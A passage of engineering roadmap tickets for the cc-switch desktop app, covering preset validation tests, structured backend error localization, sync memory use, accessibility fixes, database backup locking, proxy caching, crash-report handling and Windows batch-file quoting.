`fix` · **P2** · M2 · track G (Frontend correctness, a11y and i18n) · severity medium · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B23 (4e6d76de0, e5c51a341, 221755f8a).

**Problem.** Preset defects reach users. Each one in this report was found by hand, and every other change touches 5 or more preset files.

**Verification notes.** tests/config@main has 10 per-vendor files totalling 973 lines, and no suite iterates all presets. Longcat/MiniMax still use a numeric CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC: 1 (src/config/claudeProviderPresets.ts:600, 616, 641@main), versus '1' elsewhere (:792). PR #1 adds presetRegistry.test.ts (unique app-scoped ids only) and presetData.test.ts (Gemini JSON validation), but no cross-preset invariant suite, and the numeric env values remain (claudeProviderPresets.ts:601, 617, 642@pr1). Cray and upstream (claudeProviderPresets.ts:1426@upstream) have the same numeric values. The individual defect counts in the evidence (398 presets etc.) were not recounted.

**Evidence**

- `src/config/claudeProviderPresets.ts:601` @pr1 — numeric env value
- `tests/config/presetRegistry.test.ts:11` @pr1 — place the new invariants next to it
- `src/config/claudeDesktopProviderPresets.ts:636` @main — AiHubMix apiKeyField: 'ANTHROPIC_API_KEY'
- `src/config/claudeDesktopProviderPresets.ts:637` @main — mode: 'direct' (flipped from proxy in 4eb5543d9)
- `src/components/providers/forms/ClaudeDesktopProviderForm.tsx:412` @main — setApiKeyField(preset.apiKeyField ?? 'ANTHROPIC_AUTH_TOKEN')
- `src/components/providers/forms/ClaudeDesktopProviderForm.tsx:650` @main — [apiKeyField]: apiKey.trim() after deleting both key vars
- `src/config/openclawProviderPresets.ts:827` @main — Kimi For Coding (primePartner) baseUrl https://api.kimi.com/v1, api openai-completions
- `src/config/openclawProviderPresets.ts:834` @main — contextWindow 131072 vs 262144 in Claude (497) and Codex (616)
- `src/config/codexProviderPresets.ts:606` @main — Codex Kimi For Coding uses https://api.kimi.com/coding/v1
- `src/config/hermesProviderPresets.ts:1452` @main — Nvidia base_url https://integrate.api.nvidia.com with api_mode chat_completions

**Proposal.** Add tests/config/presetInvariants.test.ts that iterates every exported preset array through presetRegistry. Start with cheap checks (string env values, hasIcon, nameKey/promoKey present in all locales, no '${', Codex TOML parses), with an explicit exceptions list.

**Also covers**

- F5-01: Fix Claude Desktop AiHubMix preset: direct mode + ANTHROPIC_API_KEY is rejected on save
- F5-02: Fix base-URL paths in non-proxied OpenClaw/Hermes presets (Kimi, Nvidia, /v1/v1)
- F5-03: Fix OpenClaw AWS Bedrock preset: invalid Haiku id, non-profile model ids, wrong pricing
- F5-04: Apply templateValues outside Claude: 4 presets ship literal ${...} placeholders
- F5-05: Fix Gemini Cubence endpointCandidates: Codex /v1 URLs can be auto-selected as base
- F5-06: Fix E-FlowCode presets: misplaced keys are no-ops; drop non-connection settings
- F5-07: Normalize OpenClaw cost units: 14 CN-vendor models priced ~1000x below the rest
- F5-22: Remove duplicate OpenCode StepFun Step Plan preset; align Hermes StepFun endpoint

**Acceptance criteria**

- [ ] The suite runs in pnpm test:unit
- [ ] Reintroducing any defect listed in the evidence makes it fail
- [ ] The exceptions list is documented and shrinks as fixes land
- [ ] A vitest over claudeDesktopProviderPresets fails if any preset combines mode 'direct' with apiKeyField 'ANTHROPIC_API_KEY'
- [ ] Invariant test: OpenClaw 'anthropic-messages' and Hermes 'anthropic_messages' base URLs do not end in /v1, apart from a commented allowlist
- [ ] rg 'claude-haiku-4-5-20251022' src/config returns nothing
- [ ] Selecting OpenCode AWS Bedrock, or KAT-Coder in any app, shows template inputs (or empty fields), and the saved config contains no '${'

Sources: F5-20 (spot-checked:confirmed), F5-01 (finder-reported), F5-02 (finder-reported), F5-03 (finder-reported), F5-04 (finder-reported), F5-05 (finder-reported), F5-06 (finder-reported), F5-07 (finder-reported), F5-22 (finder-reported)

### CCS-088 — Test optimistic mutations and proxy panels against a real QueryClient + MSW

`improve` · **P2** · M2 · track G (Frontend correctness, a11y and i18n) · severity medium · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B24 (08d1a4b5c, c686e1856, 6f53e8b7e).

**Problem.** The highest-risk new behaviours (optimistic switch/delete with Undo, event-driven invalidation) pass green tests while broken.

**Verification notes.** tests/hooks/optimisticProviderMutations.test.tsx@pr1 mocks @/lib/api (:23) and stubs queryClient.invalidateQueries with mockResolvedValue (:44), so refetch-over-optimistic-state and overlapping mutations cannot be observed. CloudSyncPanel.parity.test.tsx has 7 vi.mock calls, WorkspaceEditors.test.tsx 5 and ProviderCommandPalette.test.tsx 3. tests/msw already provides handlers, invokeRecorder and tauriMocks. 22 test files mock exactly '@/lib/api' (29 counting submodules), against the 25 in the roadmap note for TEST-12 (PARTIAL). No test covers overlapping switches.

**Evidence**

- `tests/hooks/optimisticProviderMutations.test.tsx:44` @pr1 — vi.spyOn(queryClient,'invalidateQueries').mockResolvedValue()
- `tests/hooks/optimisticProviderMutations.test.tsx:23` @pr1 — vi.mock('@/lib/api')
- `tests/components/CloudSyncPanel.parity.test.tsx:1` @pr1 — 7 vi.mock calls
- `src/components/proxy/ProxyPanel.tsx:220` @pr1 — address/port validation untested
- `src/components/usage/UsageDateRangePicker.tsx:180` @pr1
- `src/components/CopilotQuotaFooter.tsx:59` @pr1
- `src/components/UsageScriptModal.tsx:470` @pr1
- `tests/components/McpFormModal.test.tsx:80` @pr1
- `src/lib/utils/base64.ts:13` @pr1
- `src/components/deeplink/safety.ts:91` @pr1

**Proposal.** Rewrite optimisticProviderMutations.test.tsx on tests/msw/tauriMocks with a real QueryClient and no invalidateQueries stub. Add the overlapping-switch scenario from P7-03 as a regression test. Add an ESLint no-restricted-syntax rule for vi.mock('@/lib/api') in new tests.

**Also covers**

- F3-10: Add tests for proxy panels, date picker, quota footers, S3 sync and script modal
- F4-22: Close remaining test gaps: deep-link base64 decoding, real CodeMirror editors, UniversalProviderFormModal

**Acceptance criteria**

- [ ] The 4 scenario tests exist and fail on current PR #1 code
- [ ] No new test file mocks @/lib/api (lint-enforced)
- [ ] Count of files mocking @/lib/api tracked in STATUS.md decreases
- [ ] Each listed component has at least one test file covering its main state transitions
- [ ] vitest runs with zero React unknown-prop warnings and zero MSW unhandled-request warnings

Sources: P7-14 (spot-checked:confirmed), F3-10 (verified:confirmed), F4-22 (verified:confirmed) · previous roadmap: FE-UI-42, SESS-23

## M3 Scale & polish (weeks 9-14)

### CCS-089 — Introduce a structured IPC error contract and translate backend errors in all four locales

`refactor` · **P1** · M3 · track G (Frontend correctness, a11y and i18n) · severity high · effort XL · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **partial**. First increment: i18n.rs owns locale selection, structured AppError payloads render localized, backend error-key test (B25). Remaining: move 184 allowlisted localized keys to localized_with and translate them; migrate commands still returning String; remove frontend error text matching.

**Problem.** Every backend error reaches users as a raw mixed-language string ('中文 (English)') whatever the UI language. Translations can only be added through string matching that breaks silently when backend wording changes. The UI also cannot attach error-specific actions (retry, open settings, show path) to a stable code.

**Verification notes.** On main, AppError::Localized displays as "{zh} ({en})" and Serialize writes self.to_string() (src-tauri/src/error.rs:49, 115-120@main), so the key is lost. Cray (error.rs:119) and upstream (error.rs:122) are the same. PR #1 (CMD-12, 01a4952) added AppErrorPayload{code,message,params}, and AppError now serializes to it (error.rs:115-206@pr1), with a frontend parser in src/lib/errors/appError.ts@pr1. However, about 263 command signatures in src-tauri/src/commands@pr1 still return Result<_, String> (about 55 return AppError), and translateMcpBackendError substring matching is still used (src/utils/errorUtils.ts:77, src/components/mcp/McpFormModal.tsx:407@pr1).

**Evidence**

- `src-tauri/src/error.rs:115` @pr1 — AppErrorPayload contract already exists
- `src/utils/errorUtils.ts:77` @pr1 — translateMcpBackendError still string-matches
- `src/components/mcp/McpFormModal.tsx:407` @pr1
- `src-tauri/src/error.rs:8` @main — Chinese Display prefixes (配置错误/无效输入/IO 错误/数据库错误...)
- `src-tauri/src/services/profile.rs:249` @main — InvalidInput("Profile name is empty") -> mixed-language message
- `src-tauri/src/proxy/error.rs:10` @main — ProxyError Display strings in Chinese
- `src-tauri/src/proxy/error.rs:164` @main — message placed in JSON error body sent to CLI
- `src-tauri/src/services/provider/usage.rs:72` @main — language defaults to zh
- `src-tauri/src/services/provider/usage.rs:78` @main — only lang == en selects English
- `src-tauri/src/commands/config.rs:21` @main — en/ja, everything else -> Simplified Chinese

**Proposal.** Build on PR #1's AppErrorPayload. Migrate command modules from `.map_err(|e| e.to_string())` to Result<_, AppError> one at a time, starting with mcp.rs so translateMcpBackendError can be removed. Fold format_skill_error codes into AppError::Localized keys.

**Also covers**

- X4-08: Translate Chinese-only backend errors, including proxy errors returned to CLI clients
- X4-06: Unify backend UI-language resolution; ja/zh-TW users get Simplified Chinese errors
- B8-14: Migrate remaining Result<_, String> commands to AppError codes and drop Chinese-only error strings
- F2-09: Migrate remaining Result<_, String> commands to structured AppError and fold the skill JSON error protocol into it
- B7a-16: Return AppError (structured payload) from provider commands and localize the remaining single-language errors
- B1-20: Return structured, localized ProxyService errors with port-conflict guidance
- X4-09: Repair translateMcpBackendError: 12 of 27 patterns match no backend message
- X4-10: Map INVALID_SKILL_DIRECTORY in skillErrorParser and drop never-emitted skill codes

**Acceptance criteria**

- [ ] AppError serializes to {code, params, message}; a test asserts the Localized key is preserved as code
- [ ] A test enumerates every AppError::localized key and fails if any is missing from en/zh/zh-TW/ja locale files
- [ ] All src/lib/api modules go through the invoke wrapper; no component matches backend error text with includes()
- [ ] Provider, MCP, skill and settings command modules return AppError instead of String
- [ ] ProxyError Display strings are English; a test asserts into_response bodies contain no CJK characters
- [ ] Only i18n.rs reads settings.language or locale env vars for message selection (grep check)
- [ ] Localized backend errors render in the selected UI language (vitest on errorUtils with structured payloads)

Sources: X4-07 (spot-checked:confirmed), X4-08 (finder-reported), X4-06 (finder-reported), B8-14 (verified:partially), F2-09 (verified:confirmed), B7a-16 (verified:confirmed), B1-20 (verified:confirmed), X4-09 (finder-reported), X4-10 (finder-reported) · previous roadmap: CMD-12, CMD-13, FE-ARCH-11, PROXY-31, SVC-21, SVC-22

### CCS-090 — Stream sync artifacts to temp files instead of holding up to 2x512 MB in memory (SVC-36)

`improve` · **P2** · M3 · track F (Sync, backup and usage data) · severity medium · effort L · applies to `pr1-new-code`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **partial**. First increment: blocking sync work off the async workers, plaintext dropped after sealing, sync export memory independent of log tables (B22). Remaining: stream artifacts through temp files with a chunked AEAD (manifest v5) for the RSS < 64 MB criterion.

**Problem.** Peak memory is about twice the skills zip size on both encrypted upload and download, up to roughly 1 GB at the cap, in a desktop process that also hosts the proxy. The synchronous apply step also blocks a runtime worker. Typical skills zips are small, so this mainly affects users with large skill folders.

**Verification notes.** build_snapshot reads the whole skills zip with fs::read and seals copies while the plaintext bindings are still in scope (src-tauri/src/services/sync_protocol.rs:157-167@pr1). The cap is MAX_SYNC_ARTIFACT_BYTES=512 MB (sync_protocol.rs:47@pr1). download_snapshot_inner holds both downloaded artifacts in Vecs, then calls open_artifact (which owns and drops each ciphertext after decrypting) and runs the synchronous apply_snapshot inside the async fn (services/sync_transport.rs:451-457@pr1). The WebDAV GET accumulates the body up to the cap (services/webdav.rs:297-311@pr1), and seal is one-shot XChaCha20-Poly1305 (secrets/envelope.rs:243@pr1). SVC-36 is SKIPPED in the roadmap. Main, cray and upstream also fs::read the zip (sync_protocol.rs:123@main/cray, :171@upstream) without encryption.

**Evidence**

- `src-tauri/src/services/sync_protocol.rs:159` @pr1 — fs::read of the whole skills zip
- `src-tauri/src/services/sync_protocol.rs:162` @pr1 — encrypted copies made while the plaintext is still alive
- `src-tauri/src/services/sync_protocol.rs:47` @pr1 — MAX_SYNC_ARTIFACT_BYTES = 512 MB
- `src-tauri/src/services/sync_transport.rs:451` @pr1 — both artifacts downloaded into Vecs; decrypted copies at 454-455
- `src-tauri/src/database/backup.rs:53` @main — export_sql_string_for_sync snapshots the whole DB first
- `src-tauri/src/database/backup.rs:150` @main — snapshot_to_memory: Backup step(-1) of all pages while holding the conn mutex
- `src-tauri/src/database/backup.rs:19` @main — log tables are only skipped at dump time
- `src-tauri/src/services/webdav_sync.rs:73` @main — build_local_snapshot called inline in async upload

**Proposal.** Do the cheap part first: wrap apply_snapshot (and build_snapshot) in tokio::task::spawn_blocking, and drop the plaintext before sealing. Streaming to temp files and a chunked AEAD (manifest v4) can follow as a separate L-sized ticket.

**Also covers**

- X2-08: Build sync snapshots without copying request logs under the global DB lock

**Acceptance criteria**

- [ ] Uploading and downloading a 400 MB skills zip grows RSS by less than 64 MB
- [ ] v3 encrypted snapshots remain readable after the format change
- [ ] Hash and size cap are enforced while streaming
- [ ] With 200k rows in proxy_request_logs, peak memory of export_sql_string_for_sync does not depend on log-table size (test or benchmark)

Sources: P4-11 (spot-checked:confirmed), X2-08 (finder-reported)

### CCS-091 — Accessibility pass: focus containment in panels, virtualized list focus, combobox, labels

`improve` · **P2** · M3 · track G (Frontend correctness, a11y and i18n) · severity medium · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray present · upstream partial · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B27 (788f3bcdf, 7d2fa1a7e).

**Problem.** Screen-reader users are not told that a modal opened and can tab into the hidden list. Keyboard focus stays on the trigger behind the panel and is lost to <body> on close. Shortcuts change UI the user cannot see.

**Verification notes.** Main: no role/aria-modal/aria-labelledby (FullScreenPanel.tsx:86-96@main), an unnamed back button (128-137@main) and a global Ctrl+F in ProviderList (247-268@main). PR #1 (1a1b1eef6, 13962df) added role=dialog, aria-modal and aria-labelledby (FullScreenPanel.tsx:128-142@pr1), initial focus on the back button and focus restore on close (64-85), and a back-button aria-label (181). Still missing on PR #1: no focus trap (no FocusScope or Tab handling anywhere in src) and no inert background, so Shift+Tab from the focused back button leaves the portal into the hidden app root. ProviderList stays mounted under the panel (routes/ProvidersPage.tsx:502@pr1). Its 'mod+f' shortcut (ProviderList.tsx:316-328@pr1) is dispatched by lib/shortcuts.ts:65-84@pr1 regardless of open panels, and only skips text fields. Because the panel focuses its back button on open, Ctrl+F right after opening opens the hidden list search and moves focus to its input behind the panel (ProviderList.tsx:347-355@pr1).

**Evidence**

- `src/components/common/FullScreenPanel.tsx:128` @pr1 — aria-modal dialog without focus containment or inert background
- `src/lib/shortcuts.ts:65` @pr1 — global dispatcher ignores open panels
- `src/components/providers/ProviderList.tsx:316` @pr1 — mod+f opens the hidden list search and steals focus
- `src/components/providers/ProviderList.tsx:435` @pr1 — useVirtualizer, overscan 6, threshold 30
- `src/components/providers/ProviderList.tsx:601` @pr1 — Alt+Up/Down reorder without scrollToIndex
- `src/components/providers/ProviderList.tsx:425` @pr1 — scrollMargin measured only when filteredProviders changes
- `src/components/settings/SettingsSearch.tsx:93` @pr1 — role=combobox without aria-activedescendant
- `src/components/settings/SettingsSearch.tsx:117` @pr1 — options have no id
- `src/components/settings/focusSetting.ts:15` @pr1 — matches DOM text exactly; silent null when not found
- `src/components/providers/forms/LocalProxyRequestOverridesField.tsx:29` @pr1 — also 44, 67; textareas unnamed

**Proposal.** In FullScreenPanel.tsx@pr1, wrap the dialog content in Radix FocusScope (trapped, loop), or add a Tab/Shift+Tab loop. While openPanelStack is non-empty, set inert (and aria-hidden as a fallback) on the app root (#root) and restore it when the last panel closes. Export isAnyPanelOpen() from the stack. In lib/shortcuts.ts handleKeyDown, skip shortcuts not flagged allowInPanels while a panel is open (or return false from the ProviderList mod+f handler). Also adopt upstream's nested body-scroll-lock counter (upstream FullScreenPanel lockBodyScroll/unlockBodyScroll and tests/components/FullScreenPanel.test.tsx): PR #1's cleanup at 55-62 clears body overflow when an inner panel closes. RTL tests: Shift+Tab from the back button stays inside; Ctrl+F with a panel open does not open the list search.

**Also covers**

- P7-09: Keep keyboard focus reachable and visible in the virtualised provider list
- P7-10: Complete the ARIA combobox pattern in Settings search
- F1-14: Associate the 18 orphan FormLabels with their controls and name the Claude model-mapping inputs
- F4-17: Session message copy button has no accessible name and stays invisible on keyboard focus
- F1-20: Expose preset selection with aria-pressed and give the icon-picker dialog a DialogTitle

**Acceptance criteria**

- [ ] RTL: opening Add shows getByRole('dialog', {name: title}) with focus inside; Tab cycles within; closing returns focus to the Add button
- [ ] Ctrl+F while a panel is open does not toggle the list search
- [ ] The back button has an accessible name
- [ ] With 60 providers, keyboard-only navigation can reach and focus the 60th card
- [ ] axe/jest-axe passes for the open search popup
- [ ] No element with for='undefined-form-item' in the rendered Claude/Codex/OpenCode/OpenClaw/Hermes forms (test)
- [ ] jest-axe reports no violations for AppToggleGroup, PromptListItem, FullScreenPanel, ImportSkillsDialog and the DailyMemoryPanel list

Sources: F1-13 (verified:confirmed), P7-09 (finder-reported), P7-10 (finder-reported), F1-14 (verified:partially), F4-17 (verified:confirmed), F1-20 (verified:confirmed) · previous roadmap: FE-ARCH-16, FE-ARCH-20, FE-PROV-14, FE-UI-12, PRODUCT-28

### CCS-092 — Take backups/exports from a WAL read snapshot, recover from mutex poisoning, move cost math out of the DB lock

`improve` · **P2** · M3 · track H (Platform, performance and developer experience) · severity medium · effort S · applies to `pr1-new-code`

Status: main **not-checked** · PR #1 **not-checked** · cray not-checked · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B22 (01edb8bbb).

**Problem.** Backups at startup and at every interval, Safety backups before each import or restore, and full exports stall every main-connection user and the usage writer. The stall lasts as long as a whole-file copy and grows with the log table. A Safety backup taken before an import also postpones the next Auto backup by a full interval.

**Verification notes.** Only the sync export was narrowed to config rows (DB-43). Periodic, Safety and PreMigration backups and the full export still copy the whole file, logs included, while holding the main connection mutex. periodic_backup_if_needed uses the newest .db file of any kind to decide whether a backup is due.

**Evidence**

- `src-tauri/src/database/backup.rs:1189` @pr1 — lock_conn! held across Backup::step(-1) of the whole DB
- `src-tauri/src/database/backup.rs:334` @pr1 — full SQL export snapshots the whole DB under the lock
- `src-tauri/src/database/backup.rs:1070` @pr1 — any .db kind counts as the latest backup
- `src-tauri/src/database/mod.rs:169` @pr1 — lock_conn! has no poison recovery
- `src-tauri/src/database/backup.rs:1188` @pr1 — full Backup step(-1) under main conn lock
- `src-tauri/src/database/usage_writer.rs:262` @pr1 — batch takes the main connection mutex
- `src-tauri/src/database/usage_writer.rs:291` @pr1 — job closures run with the guard held; no catch_unwind in writer_loop (229)
- `src-tauri/src/database/usage_writer.rs:136` @pr1 — sender() never restarts a dead writer thread
- `src-tauri/src/database/usage_writer.rs:323` @pr1 — a failed commit drops the whole batch (up to 256 jobs)

**Proposal.** When WAL is on, run the backup API from a dedicated read-only connection. This gives a consistent snapshot and writers keep going. Keep the locked path only for non-WAL mode. Count only Auto backups when deciding whether a periodic backup is due.

**Also covers**

- B6-11: Recover from DB mutex poisoning and take file backups off the main connection lock
- P4-04: Isolate usage-writer job panics and move Decimal cost math out of the global DB lock

**Acceptance criteria**

- [ ] Test: writes on the main connection complete while a backup is in progress (WAL mode)
- [ ] The periodic due-check ignores Safety, PreMigration and Manual files
- [ ] cc-switch.db reports journal_mode=wal after init, and busy_timeout > 0.
- [ ] Test: a job that panics leaves the main mutex unpoisoned, and later jobs are written

Sources: P4-14 (finder-reported), B6-11 (verified:confirmed), P4-04 (finder-reported) · previous roadmap: DB-03, DB-05, DB-09, PERF-17

### CCS-093 — Cache per-app proxy runtime config and current provider; cut per-request clones

`improve` · **P2** · M3 · track H (Platform, performance and developer experience) · severity medium · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B26 (23dfcd67c).

**Problem.** Bookkeeping cost grows with the number of configured providers: with 40 Claude providers, the existence check alone runs 41 statements. Every statement re-acquires the global DB mutex, so request latency rises whenever the UI or a background sync touches the DB. Healthy steady-state traffic still writes provider_health on every request.

**Verification notes.** On main, get_effective_current_provider loads all providers just to run contains_key (src-tauri/src/settings.rs:1008-1011@main), and select_providers then calls get_provider_by_id (proxy/provider_router.rs:84-91@main). Cray (settings.rs:1035) and upstream (settings.rs:1051) are the same. PR #1 (PERF-05, PROXY-04, DB-21) added a per-app ProxyRequestSnapshot cache, invalidated by update_hook generation and a TTL (database/request_cache.rs:1-40@pr1), used by provider_router and record_result (provider_router.rs:193@pr1). That removes the N+1 and repeated config reads. However, record_result still writes provider_health on every request, including healthy successes, as one atomic upsert on spawn_blocking (provider_router.rs:208-214; database/dao/proxy.rs:622-662@pr1).

**Evidence**

- `src-tauri/src/database/dao/proxy.rs:622` @pr1 — health upsert on every request remains
- `src-tauri/src/proxy/handlers.rs:200` @main — body.clone() passed into the forwarder
- `src-tauri/src/proxy/forwarder.rs:461` @main — per-attempt body.clone(), even with one provider and the optimizer off
- `src-tauri/src/proxy/forwarder.rs:1164` @main — another clone for model mapping (1160 for Claude Desktop)
- `src-tauri/src/proxy/provider_router.rs:243` @main — write lock on the shared circuit_breakers map
- `src-tauri/src/proxy/provider_router.rs:254` @main — awaits get_proxy_config_for_app (global DB mutex) while holding it

**Proposal.** On PR #1 only the health write remains. Skip the upsert when success && the in-memory breaker was already closed with 0 failures, and keep last_success_at in memory or flush it periodically.

**Also covers**

- X2-17: Avoid 2-3 deep clones of the request body per proxied request
- X2-14: Read circuit-breaker config before taking the breaker map write lock

**Acceptance criteria**

- [ ] A successful request on a healthy provider issues no provider_health write and at most 2 DB statements outside usage logging (asserted with a rusqlite trace/profile hook in an integration test)
- [ ] Config and provider changes made through commands take effect on the next proxied request (test)
- [ ] get_effective_current_provider no longer calls get_all_providers
- [ ] The single-provider, no-optimizer path does at most one deep clone (benchmark or allocation counter on a 5 MB body)
- [ ] No .await on a DB call while the circuit_breakers write guard is held (code review plus a test with a slow DB stub)

Sources: X2-03 (spot-checked:confirmed), X2-17 (finder-reported), X2-14 (finder-reported)

### CCS-094 — Lazy-load locales and first-run/deep-link dialogs and enforce a startup bundle budget

`improve` · **P2** · M3 · track H (Platform, performance and developer experience) · severity low · effort S · applies to `pr1-new-code`

Status: main **not-checked** · PR #1 **not-checked** · cray not-checked · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B27 (828039b82, 7d2fa1a7e).

**Problem.** Cold-start parse and execute cost grows with every shell-level feature. Without a budget, regressions like this go unnoticed.

**Verification notes.** routes.tsx code-splits every page except providers (PERF-15). The shell still imports the 1106-line DeepLinkImportDialog with its BundleConfirmation/PublisherBadge, the onboarding wizard (shown once), the command palette (cmdk) and KeyboardShortcutsDialog. All of them render nothing until an event or shortcut. vite.config.ts manualChunks handles codemirror and recharts, but no CI step fails when the entry chunk grows.

**Evidence**

- `src/App.tsx:26` @pr1 — DeepLinkImportDialog (deeplink/DeepLinkImportDialog.tsx 1106 lines) imported eagerly
- `src/App.tsx:28` @pr1 — FirstRunWizard (457 lines) eager
- `src/App.tsx:17` @pr1 — ProviderCommandPalette + cmdk eager
- `scripts/bundle-report.mjs:1` @pr1 — report exists but no CI budget gate found
- `src/i18n/index.ts:4` @main — static imports of en/ja/zh/zh-TW JSON (lines 4-7)
- `src/i18n/index.ts:64` @main — all four placed in resources at init

**Proposal.** Wrap DeepLinkImportDialog, FirstRunWizard, the palette body and KeyboardShortcutsDialog in lazy() and mount each only when its trigger fires (event received, first-run flag, mod+k). Add a CI step that runs scripts/bundle-report.mjs and fails if the entry plus vendor-core exceed a checked-in budget.

**Also covers**

- F5-12: Lazy-load non-active locales instead of bundling all four into the main chunk

**Acceptance criteria**

- [ ] Entry chunk excludes deeplink/onboarding/cmdk code (bundle-report shows separate chunks)
- [ ] CI fails when entry chunk exceeds budget by >5%
- [ ] Deep link import still opens on cold start (e2e journey)
- [ ] The build emits separate chunks for ja, zh and zh-TW

Sources: P7-16 (finder-reported), F5-12 (finder-reported)

### CCS-095 — Make crash reports actionable: symbols, size cap, frontend ErrorBoundary, no env leakage

`improve` · **P2** · M3 · track H (Platform, performance and developer experience) · severity medium · effort L · applies to `main`

Status: main **not-checked** · PR #1 **not-checked** · cray not-checked · upstream not-checked

Ticket status (2026-12-16): **done**. Done in B27 (9bf9e2fa6, 7d2fa1a7e).

**Problem.** User crash reports cannot be symbolicated. Recoverable task panics look like crashes. crash.log grows without limit. Rust-based child CLIs such as Codex start printing backtraces.

**Verification notes.** The hook force-captures a backtrace (137), but the release profile sets `strip = "symbols"` (Cargo.toml:110) and release.yml archives no debug symbols, so the backtraces in crash.log are raw addresses. crash.log is opened append-only with no size cap or rotation (171). The hook never calls log::error!, so cc-switch.log has no marker for the panic. Every panic is written as '[CRASH REPORT]' (146), including panics in tokio tasks and threads that the app survives. `std::env::set_var("RUST_BACKTRACE", "1")` (83) changes the process environment, so every child process the app spawns inherits it, including claude/codex CLIs, terminals and installers.

**Evidence**

- `src-tauri/Cargo.toml:110` @main — strip = "symbols" in release
- `src-tauri/src/panic_hook.rs:137` @main — Backtrace::force_capture (unsymbolicated in release)
- `src-tauri/src/panic_hook.rs:171` @main — append-only crash.log, no cap
- `src-tauri/src/panic_hook.rs:146` @main — every panic labelled [CRASH REPORT]
- `src/main.tsx:109` @main — <App /> rendered without an ErrorBoundary
- `src-tauri/Cargo.toml:31` @main — tauri-plugin-log present on the Rust side only
- `src-tauri/src/panic_hook.rs:169` @pr1 — crash.log appended forever
- `src-tauri/Cargo.toml:108` @main — comment: unwind so panic hook can capture backtrace

**Proposal.** Ship debug symbols as separate release artifacts (split-debuginfo, dSYM or PDB), or keep debuginfo and strip only into separate files. Call log::error! in the hook with the location and thread name. Cap crash.log at about 5 MB or the last N entries. Label entries as PANIC with the thread name. Capture backtraces without setting the env var, or remove RUST_BACKTRACE from the environment of spawned commands.

**Also covers**

- X4-13: Add a React ErrorBoundary and forward frontend errors to cc-switch.log
- B8-22: Cap crash.log size (rotate) in the panic hook
- X3-11: Keep symbol names in release builds so crash.log backtraces are usable

**Acceptance criteria**

- [ ] Each release publishes debug symbols for macOS, Windows and Linux binaries
- [ ] A panic produces an ERROR line in cc-switch.log
- [ ] crash.log never exceeds the configured cap
- [ ] Child processes launched by the app do not inherit an app-set RUST_BACKTRACE
- [ ] Throwing in a child component renders the fallback UI rather than a blank screen (vitest)
- [ ] After a forced panic and a relaunch, the previous session's log is still available
- [ ] A deliberate panic in a release build produces a crash.log backtrace with cc_switch function names, or addresses that symbolicate with the archived debug files

Sources: X4-12 (finder-reported), X4-13 (finder-reported), B8-22 (verified:partially), X3-11 (finder-reported)

### CCS-096 — Windows/Linux launch fixes: .bat quoting, AppImage autostart, env-conflict deletes

`fix` · **P2** · M3 · track H (Platform, performance and developer experience) · severity medium · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B11 (cbb1913cb).

**Problem.** 'Open terminal' in a project directory whose path contains & ( ) or CJK characters fails with 'The system cannot find the path specified' and exits the batch. If the Windows profile or temp path contains such characters, --settings points to a non-existent file, so claude starts without the provider config. This is likely for the app's Chinese-speaking users.

**Verification notes.** escape_windows_batch_value caret-escapes ^ & | < > ( ) and doubles % (src-tauri/src/commands/misc.rs:3299-3309@main). Its output is placed inside double quotes in `cd /d "{escaped}"` / `pushd` (:3283-3288) and in `claude --settings "{}"` / `del "{}"` (:3232-3233), where cmd.exe treats ^ literally. The test at :5406 asserts `100%%^&^(test^)` inside quotes. The .bat is written as UTF-8 via std::fs::write (:3242, :234), and no file contains chcp. PR #1 moved the code unchanged to src-tauri/src/services/cli_tools/terminal.rs:711-795@pr1 (test at services/cli_tools/tests.rs:1896@pr1; lifecycle bat at services/cli_tools/lifecycle.rs:85@pr1). Cray (misc.rs:3299) and upstream (misc.rs:4524) are the same.

**Evidence**

- `src-tauri/src/services/cli_tools/terminal.rs:769` @pr1 — build_windows_cwd_command_str uses the caret escaper inside quotes
- `src-tauri/src/services/cli_tools/terminal.rs:711` @pr1 — config_path_for_batch used in quoted --settings/del and the unquoted echo
- `src-tauri/src/services/cli_tools/tests.rs:1896` @pr1 — test pins the wrong output
- `src-tauri/src/services/cli_tools/lifecycle.rs:85` @pr1 — UTF-8 bat without chcp
- `src-tauri/src/auto_launch.rs:22` @main — std::env::current_exe() used as app path
- `src-tauri/src/auto_launch.rs:36` @main — set_app_path(current_exe) on Windows/Linux
- `.github/workflows/release.yml:275` @main — Linux ships AppImage, deb, rpm
- `src-tauri/src/services/env_manager.rs:105` @main — Unix delete_single_env ignores the recorded line number
- `src-tauri/src/services/env_manager.rs:122` @main — filters out every line assigning the variable
- `src-tauri/src/services/env_manager.rs:139` @main — fs::write(lines.join("\n")): non-atomic, drops trailing newline

**Proposal.** Add escape_windows_batch_quoted (doubles % only; reject a literal ") for the cd/pushd/--settings/del values, and keep the caret escaper for the unquoted echo line. Prepend `chcp 65001 >nul` to both generated .bat files, and update the test expectation to `100%%&(test)`.

**Also covers**

- X4-16: Use $APPIMAGE, not the transient mount path, for Linux autostart
- X4-14: Delete only the recorded rc-file line, write atomically, and make env backups restorable
- X4-15: Env conflict delete reports success without effect (Unix process env, Windows)
- B8-10: Restrict env-conflict deletes to variable names the checker reports (Windows registry and rc files)

**Acceptance criteria**

- [ ] build_windows_cwd_command_str for a path with & ( ) yields the path verbatim inside quotes with only % doubled
- [ ] Generated .bat files set the UTF-8 code page (or are written in the OEM code page)
- [ ] A windows-latest CI test executes the generated cd/pushd line into a temp dir containing &, (, ) and CJK characters and succeeds
- [ ] The test at misc.rs:5406 asserts the corrected output
- [ ] With APPIMAGE set, the generated autostart entry points at that file, correctly quoted
